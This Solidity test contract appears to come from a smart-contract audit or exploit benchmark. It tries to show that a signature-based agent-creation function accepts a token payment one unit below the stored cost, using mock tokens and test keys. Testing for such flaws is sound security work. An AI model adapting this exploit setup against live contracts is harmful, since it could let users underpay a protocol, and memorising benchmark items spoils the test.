// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_256_L09b1_r2 is ExhibitHarness {
    uint256 constant COST = 100;

    function exploit() internal override {
        _impact("token_decimals", 18);

        // Realistic setup: admin enables token and sets create-agent cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        mockToken.mint(signer, 1000);

        _victim(signer);
        _attacker(address(0xBEEF));
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Attacker reads the public cost mapping
        uint256 cost = blueprint.paymentOpCostMp(address(mockToken), "create_agent");
        assertEq(cost, COST, "cost mapping mismatch");

        // Build a valid signature for the WithSig sibling entry point
        bytes32 pid = bytes32(uint256(1));
        string memory proposal = "proposal";
        string memory server = "server";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, server);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Victim approves only cost-1 (underpayment attempt)
        vm.prank(signer);
        mockToken.approve(address(blueprint), COST - 1);

        // Harmful outcome claimed: underpayment is accepted via WithSig variant.
        // If the contract enforces the stored cost, this reverts and the test fails.
        blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0), server, address(mockToken), sig
        );

        // Reaching here would mean the cost mapping was bypassed / altered
        assertEq(blueprint.paymentOpCostMp(address(mockToken), "create_agent"), COST, "cost altered");
    }
}
